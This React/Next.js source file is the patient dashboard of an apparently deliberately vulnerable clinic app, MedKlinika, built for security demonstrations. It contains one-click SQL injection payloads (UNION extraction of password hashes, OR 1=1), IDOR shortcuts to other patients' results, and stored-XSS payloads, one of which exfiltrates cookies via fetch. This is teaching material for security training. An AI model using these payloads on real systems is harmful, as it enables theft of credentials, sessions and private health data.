'use client';

import { useCallback, useEffect, useState, type FormEvent } from 'react';
import Link from 'next/link';
import {
  Calendar,
  FileSearch,
  MessageSquarePlus,
  Search,
  ShieldAlert,
  UserCheck,
  Zap,
} from 'lucide-react';
import { HttpInspector, type HttpInspection } from '@/components/HttpInspector';
import type { SessionPayload } from '@/lib/auth';

interface LabResultRow {
  id: number | string;
  exam_name: string;
  result_value: string;
  reference_range: string;
  exam_date: string;
}

interface VisitRow {
  id: number;
  doctor_name: string;
  specialty: string;
  visit_date: string;
  summary: string;
}

interface NoteRow {
  id: number;
  content: string;
  created_at: string;
}

const IDOR_SHORTCUTS = [
  { id: 101, label: 'Wynik #101 (Jan — Morfologia)', foreign: false },
  { id: 102, label: 'Wynik #102 (Jan — Glukoza)', foreign: false },
  { id: 103, label: 'Wynik #103 (Anna — HIV!)', foreign: true },
  { id: 104, label: 'Wynik #104 (Anna — TSH)', foreign: true },
  { id: 105, label: 'Wynik #105 (Piotr — PSA!)', foreign: true },
];

const XSS_EXFIL_PAYLOAD = `<img src=x onerror="fetch('/api/attacker-log?stolen=' + encodeURIComponent(document.cookie))">`;
const XSS_ALERT_PAYLOAD = `<img src=x onerror="alert('Stored XSS w Panelu Lekarza! document.cookie: ' + document.cookie)">`;

export default function DashboardPage() {
  const [user, setUser] = useState<SessionPayload | null>(null);
  const [loadingAuth, setLoadingAuth] = useState(true);

  // Results search (SQLi UNION)
  const [query, setQuery] = useState('');
  const [results, setResults] = useState<LabResultRow[]>([]);
  const [searchError, setSearchError] = useState<string | null>(null);

  // Visits & Notes
  const [visits, setVisits] = useState<VisitRow[]>([]);
  const [notes, setNotes] = useState<NoteRow[]>([]);
  const [noteContent, setNoteContent] = useState('');
  const [noteStatus, setNoteStatus] = useState<string | null>(null);

  // Inspector
  const [inspection, setInspection] = useState<HttpInspection | null>(null);

  const fetchResults = useCallback(async (q: string) => {
    setSearchError(null);
    const endpoint = q ? `/api/results?q=${encodeURIComponent(q)}` : '/api/results';
    const res = await fetch(endpoint, { cache: 'no-store' });
    const data = await res.json();
    setInspection({
      method: 'GET',
      endpoint,
      status: res.status,
      statusText: res.statusText,
      mode: data.mode,
      executedSql: data.executedSql,
      mechanism: data.mechanism,
      body: data,
    });
    if (res.ok) {
      setResults(Array.isArray(data.results) ? data.results : []);
    } else {
      setSearchError(data.error || 'Błąd wyszukiwania wyników.');
      setResults([]);
    }
  }, []);

  const fetchAll = useCallback(async () => {
    const meRes = await fetch('/api/me', { cache: 'no-store' });
    const meData = (await meRes.json()) as { user: SessionPayload | null };
    setUser(meData.user);
    setLoadingAuth(false);

    if (!meData.user || meData.user.role !== 'patient') return;

    const [, visitsRes, notesRes] = await Promise.all([
      fetchResults(''),
      fetch('/api/visits', { cache: 'no-store' }),
      fetch('/api/notes', { cache: 'no-store' }),
    ]);

    if (visitsRes.ok) {
      const vData = (await visitsRes.json()) as { visits: VisitRow[] };
      setVisits(vData.visits);
    }
    if (notesRes.ok) {
      const nData = (await notesRes.json()) as { notes: NoteRow[] };
      setNotes(nData.notes);
    }
  }, [fetchResults]);

  useEffect(() => {
    void fetchAll();
    const onModeOrReset = () => {
      void fetchAll();
    };
    window.addEventListener('medklinika:mode-change', onModeOrReset);
    window.addEventListener('medklinika:reset', onModeOrReset);
    return () => {
      window.removeEventListener('medklinika:mode-change', onModeOrReset);
      window.removeEventListener('medklinika:reset', onModeOrReset);
    };
  }, [fetchAll]);

  const handleSearch = async (e: FormEvent<HTMLFormElement>) => {
    e.preventDefault();
    await fetchResults(query);
  };

  const handleInlineIdorTest = async (id: number) => {
    const endpoint = `/api/results/${id}`;
    const res = await fetch(endpoint, { cache: 'no-store' });
    const data = await res.json();
    setInspection({
      method: 'GET',
      endpoint,
      status: res.status,
      statusText: res.statusText,
      mode: data.mode,
      executedSql: data.executedSql,
      mechanism: data.mechanism,
      body: data,
    });
  };

  const handleSubmitNote = async (e: FormEvent<HTMLFormElement>) => {
    e.preventDefault();
    setNoteStatus(null);
    const res = await fetch('/api/notes', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: noteContent }),
    });
    const data = await res.json();
    setInspection({
      method: 'POST',
      endpoint: '/api/notes',
      status: res.status,
      statusText: res.statusText,
      mode: data.mode,
      body: data,
    });
    if (res.ok) {
      setNoteStatus(data.message);
      setNoteContent('');
      const nRes = await fetch('/api/notes', { cache: 'no-store' });
      if (nRes.ok) {
        const nData = (await nRes.json()) as { notes: NoteRow[] };
        setNotes(nData.notes);
      }
    } else {
      setNoteStatus(data.error || 'Błąd zapisu notatki.');
    }
  };

  if (loadingAuth) {
    return (
      <div className="rounded-xl border border-slate-200 bg-white p-8 text-center text-sm text-slate-600">
        Ładowanie panelu pacjenta...
      </div>
    );
  }

  if (!user) {
    return (
      <div className="rounded-xl border border-amber-200 bg-amber-50 p-6 text-center">
        <h1 className="text-xl font-bold text-slate-900">Wymagane logowanie</h1>
        <p className="mt-2 text-sm text-slate-700">
          Zaloguj się jako pacjent (np. <code>jan.kowalski@medklinika.pl</code>), aby uzyskać dostęp
          do wyników badań i notatek.
        </p>
        <Link
          href="/"
          className="mt-4 inline-flex rounded-lg bg-teal-700 px-4 py-2 text-sm font-semibold text-white hover:bg-teal-800"
        >
          Przejdź do logowania
        </Link>
      </div>
    );
  }

  if (user.role !== 'patient') {
    return (
      <div
        role="alert"
        className="rounded-xl border border-red-300 bg-red-50 p-8 text-center shadow-sm"
      >
        <ShieldAlert className="mx-auto h-10 w-10 text-red-700" aria-hidden="true" />
        <h1 className="mt-2 text-xl font-bold text-red-950">HTTP 403 — Brak uprawnień (RBAC)</h1>
        <p className="mt-2 text-sm text-red-900">
          Jesteś zalogowany jako <strong>{user.name}</strong> (rola: <code>Lekarz</code>). Panel
          Pacjenta jest dostępny wyłącznie dla użytkowników z rolą <code>Pacjent</code>.
        </p>
        <Link
          href="/doctor"
          className="mt-5 inline-flex rounded-lg bg-teal-700 px-4 py-2 text-sm font-semibold text-white hover:bg-teal-800"
        >
          Przejdź do Panelu Lekarza
        </Link>
      </div>
    );
  }

  return (
    <div className="space-y-6">
      {/* Nagłówek */}
      <div className="rounded-xl border border-slate-200 bg-white p-5 shadow-sm">
        <h1 className="text-2xl font-bold tracking-tight text-slate-900">Panel Pacjenta</h1>
        <p className="mt-1 flex items-center gap-1.5 text-sm text-slate-600">
          <UserCheck className="h-4 w-4 text-teal-700" aria-hidden="true" />
          Zalogowano jako: <strong>{user.name}</strong> ({user.email}, ID: <code>{user.userId}</code>)
        </p>
      </div>

      {/* Sekcja A: Wyszukiwarka wyników badań (SQLi UNION) */}
      <section
        aria-labelledby="results-heading"
        className="rounded-xl border border-slate-200 bg-white p-6 shadow-sm"
      >
        <div className="flex items-center gap-2 border-b border-slate-100 pb-3">
          <FileSearch className="h-5 w-5 text-teal-700" aria-hidden="true" />
          <h2 id="results-heading" className="text-lg font-semibold text-slate-900">
            Wyniki badań laboratoryjnych (SQL Injection — UNION)
          </h2>
        </div>

        <search className="mt-4">
          <form onSubmit={handleSearch} className="flex flex-col gap-2 sm:flex-row">
            <label htmlFor="results-search" className="sr-only">
              Szukaj wyniku badania
            </label>
            <input
              id="results-search"
              type="search"
              value={query}
              onChange={(e) => setQuery(e.target.value)}
              placeholder="Wyszukaj badanie (np. Glukoza lub ładunek UNION SQLi)..."
              autoCorrect="off"
              autoCapitalize="none"
              spellCheck={false}
              className="min-h-[42px] flex-1 rounded-lg border border-slate-300 px-3 py-2 text-sm font-mono text-slate-900"
            />
            <button
              type="submit"
              className="inline-flex min-h-[42px] items-center justify-center gap-1.5 rounded-lg bg-teal-700 px-4 py-2 text-sm font-semibold text-white hover:bg-teal-800"
            >
              <Search className="h-4 w-4" aria-hidden="true" />
              Szukaj
            </button>
          </form>
        </search>

        <div className="mt-3 flex flex-wrap gap-2">
          <button
            type="button"
            onClick={() => {
              const payload = "' UNION SELECT id, email, password_hash, role, name FROM users --";
              setQuery(payload);
              void fetchResults(payload);
            }}
            className="inline-flex items-center gap-1 rounded-md border border-red-300 bg-red-50 px-2.5 py-1 font-mono text-xs text-red-900 hover:bg-red-100"
          >
            <Zap className="h-3 w-3" aria-hidden="true" />
            UNION SQLi: wyciek kont i hashy bcrypt
          </button>
          <button
            type="button"
            onClick={() => {
              const payload = "' OR 1=1 --";
              setQuery(payload);
              void fetchResults(payload);
            }}
            className="inline-flex items-center gap-1 rounded-md border border-red-300 bg-red-50 px-2.5 py-1 font-mono text-xs text-red-900 hover:bg-red-100"
          >
            <Zap className="h-3 w-3" aria-hidden="true" />
            Boolean SQLi: wyniki wszystkich pacjentów
          </button>
          <button
            type="button"
            onClick={() => {
              setQuery('');
              void fetchResults('');
            }}
            className="rounded-md border border-slate-300 bg-white px-2.5 py-1 text-xs text-slate-700 hover:bg-slate-50"
          >
            Wyczyść filtr
          </button>
        </div>

        {searchError && (
          <div
            role="alert"
            className="mt-3 rounded-lg border border-red-200 bg-red-50 px-3 py-2 text-xs text-red-800"
          >
            {searchError}
          </div>
        )}

        <div
          tabIndex={0}
          role="region"
          aria-labelledby="results-table-caption"
          className="table-wrapper mt-4 rounded-lg border border-slate-200"
        >
          <table className="min-w-full border-collapse text-left text-sm">
            <caption id="results-table-caption" className="sr-only">
              Tabela wyników badań laboratoryjnych
            </caption>
            <thead className="bg-slate-100 text-xs uppercase text-slate-600">
              <tr>
                <th className="px-3 py-2.5 font-semibold">ID</th>
                <th className="px-3 py-2.5 font-semibold">Badanie / Kolumna 2</th>
                <th className="px-3 py-2.5 font-semibold">Wynik / Kolumna 3</th>
                <th className="px-3 py-2.5 font-semibold">Zakres ref. / Kolumna 4</th>
                <th className="px-3 py-2.5 font-semibold">Data / Kolumna 5</th>
                <th className="px-3 py-2.5 font-semibold">Akcja</th>
              </tr>
            </thead>
            <tbody className="divide-y divide-slate-100 text-xs">
              {results.length === 0 ? (
                <tr>
                  <td colSpan={6} className="px-3 py-6 text-center text-slate-400">
                    Brak wyników pasujących do zapytania.
                  </td>
                </tr>
              ) : (
                results.map((r, idx) => (
                  <tr key={`${r.id}-${idx}`} className="hover:bg-slate-50">
                    <td className="px-3 py-2 font-mono font-semibold text-slate-700">{r.id}</td>
                    <td className="px-3 py-2 font-medium text-slate-900">{r.exam_name}</td>
                    <td className="max-w-xs break-all px-3 py-2 font-mono text-slate-700">
                      {r.result_value}
                    </td>
                    <td className="px-3 py-2 text-slate-600">{r.reference_range}</td>
                    <td className="px-3 py-2 text-slate-600">{r.exam_date}</td>
                    <td className="px-3 py-2">
                      {Number(r.id) >= 100 ? (
                        <Link
                          href={`/results/${r.id}`}
                          className="font-semibold text-teal-700 hover:underline"
                        >
                          Szczegóły →
                        </Link>
                      ) : (
                        <span className="text-red-600">Wyciek SQLi!</span>
                      )}
                    </td>
                  </tr>
                ))
              )}
            </tbody>
          </table>
        </div>
      </section>

      {/* Sekcja B: Symulator IDOR / BOLA */}
      <section
        aria-labelledby="idor-heading"
        className="rounded-xl border border-slate-200 bg-white p-6 shadow-sm"
      >
        <div className="flex items-center gap-2 border-b border-slate-100 pb-3">
          <ShieldAlert className="h-5 w-5 text-red-600" aria-hidden="true" />
          <h2 id="idor-heading" className="text-lg font-semibold text-slate-900">
            Symulator IDOR / BOLA (GET /api/results/[id])
          </h2>
        </div>
        <p className="mt-2 text-xs text-slate-600">
          Kliknij przycisk, aby otworzyć stronę szczegółów wyniku lub przetestować endpoint API w
          inspektorze poniżej. W trybie podatnym pacjent #1 może podejrzeć wyniki{' '}
          <strong>Anny Nowak (#103, #104)</strong> i <strong>Piotra Zielińskiego (#105)</strong>.
        </p>
        <div className="mt-4 grid gap-2.5 sm:grid-cols-2 lg:grid-cols-5">
          {IDOR_SHORTCUTS.map((item) => (
            <div
              key={item.id}
              className={`flex flex-col justify-between rounded-lg border p-3 text-xs ${
                item.foreign
                  ? 'border-red-200 bg-red-50/70'
                  : 'border-emerald-200 bg-emerald-50/60'
              }`}
            >
              <span className="font-semibold text-slate-900">{item.label}</span>
              <div className="mt-2 flex gap-1.5">
                <Link
                  href={`/results/${item.id}`}
                  className="flex-1 rounded bg-slate-900 px-2 py-1 text-center font-medium text-white hover:bg-slate-700"
                >
                  Otwórz
                </Link>
                <button
                  type="button"
                  onClick={() => void handleInlineIdorTest(item.id)}
                  className="rounded border border-slate-300 bg-white px-2 py-1 font-medium text-slate-800 hover:bg-slate-100"
                >
                  API
                </button>
              </div>
            </div>
          ))}
        </div>
      </section>

      <div className="grid gap-6 lg:grid-cols-2">
        {/* Sekcja C: Notatka dla lekarza (Stored XSS) */}
        <section
          aria-labelledby="note-heading"
          className="rounded-xl border border-slate-200 bg-white p-6 shadow-sm"
        >
          <div className="flex items-center gap-2 border-b border-slate-100 pb-3">
            <MessageSquarePlus className="h-5 w-5 text-amber-600" aria-hidden="true" />
            <h2 id="note-heading" className="text-lg font-semibold text-slate-900">
              Notatka dla lekarza (Stored XSS)
            </h2>
          </div>

          <form onSubmit={handleSubmitNote} className="mt-4 space-y-3">
            <div className="flex flex-col gap-1.5">
              <label htmlFor="doctor-note" className="text-sm font-medium text-slate-800">
                Opis objawów przed wizytą (lub ładunek XSS)
              </label>
              <textarea
                id="doctor-note"
                rows={4}
                required
                value={noteContent}
                onChange={(e) => setNoteContent(e.target.value)}
                placeholder="Wpisz wiadomość dla lekarza..."
                className="rounded-lg border border-slate-300 p-3 font-mono text-xs text-slate-900"
              />
            </div>

            <div className="flex flex-wrap gap-2">
              <button
                type="button"
                onClick={() => setNoteContent(XSS_EXFIL_PAYLOAD)}
                className="rounded-md border border-red-300 bg-red-50 px-2.5 py-1 text-xs font-medium text-red-900 hover:bg-red-100"
              >
                Wstaw XSS: kradzież sesji (fetch)
              </button>
              <button
                type="button"
                onClick={() => setNoteContent(XSS_ALERT_PAYLOAD)}
                className="rounded-md border border-amber-300 bg-amber-50 px-2.5 py-1 text-xs font-medium text-amber-900 hover:bg-amber-100"
              >
                Wstaw XSS: alert(document.cookie)
              </button>
              <button
                type="button"
                onClick={() =>
                  setNoteContent(
                    'Od wczoraj mam stan podgorączkowy 37.6°C i lekki ból gardła rano.'
                  )
                }
                className="rounded-md border border-slate-300 bg-white px-2.5 py-1 text-xs text-slate-700 hover:bg-slate-50"
              >
                Zwykła notatka
              </button>
            </div>

            <button
              type="submit"
              className="inline-flex min-h-[42px] items-center justify-center rounded-lg bg-amber-600 px-4 py-2 text-sm font-semibold text-white hover:bg-amber-700"
            >
              Wyślij notatkę do lekarza
            </button>
          </form>

          {noteStatus && (
            <div
              role="status"
              aria-live="polite"
              className="mt-3 rounded-lg border border-teal-200 bg-teal-50 p-3 text-xs text-teal-900"
            >
              {noteStatus}
            </div>
          )}

          <p className="mt-3 rounded-lg bg-slate-50 p-3 text-xs text-slate-600">
            <strong>Krok 2 demonstracji XSS:</strong> Po wysłaniu złośliwej notatki kliknij{' '}
            <strong>Wyloguj</strong> w górnym pasku, a następnie zaloguj się na stronie głównej jako{' '}
            <code>dr.wisniewski@medklinika.pl</code>, aby otworzyć Panel Lekarza (<code>/doctor</code>).
          </p>

          <div className="mt-4 space-y-2">
            <h3 className="text-xs font-semibold uppercase tracking-wide text-slate-500">
              Twoje wysłane notatki ({notes.length})
            </h3>
            {notes.map((n) => (
              <div
                key={n.id}
                className="rounded-lg border border-slate-200 bg-slate-50 p-2.5 text-xs"
              >
                <div className="mb-1 text-[11px] text-slate-400">{n.created_at}</div>
                <p className="whitespace-pre-wrap break-all font-mono text-slate-800">
                  {n.content}
                </p>
              </div>
            ))}
          </div>
        </section>

        {/* Sekcja D: Historia wizyt */}
        <section
          aria-labelledby="visits-heading"
          className="rounded-xl border border-slate-200 bg-white p-6 shadow-sm"
        >
          <div className="flex items-center gap-2 border-b border-slate-100 pb-3">
            <Calendar className="h-5 w-5 text-teal-700" aria-hidden="true" />
            <h2 id="visits-heading" className="text-lg font-semibold text-slate-900">
              Historia wizyt lekarskich
            </h2>
          </div>

          <div className="mt-4 space-y-3">
            {visits.length === 0 ? (
              <p className="text-sm text-slate-500">Brak zarejestrowanych wizyt.</p>
            ) : (
              visits.map((v) => (
                <article
                  key={v.id}
                  className="rounded-lg border border-slate-200 bg-slate-50 p-3.5 text-xs"
                >
                  <div className="flex items-center justify-between gap-2">
                    <span className="font-semibold text-slate-900">{v.specialty}</span>
                    <span className="font-mono text-slate-500">{v.visit_date}</span>
                  </div>
                  <p className="mt-0.5 text-slate-600">{v.doctor_name}</p>
                  <p className="mt-2 text-slate-800">{v.summary}</p>
                </article>
              ))
            )}
          </div>
        </section>
      </div>

      <HttpInspector inspection={inspection} />
    </div>
  );
}
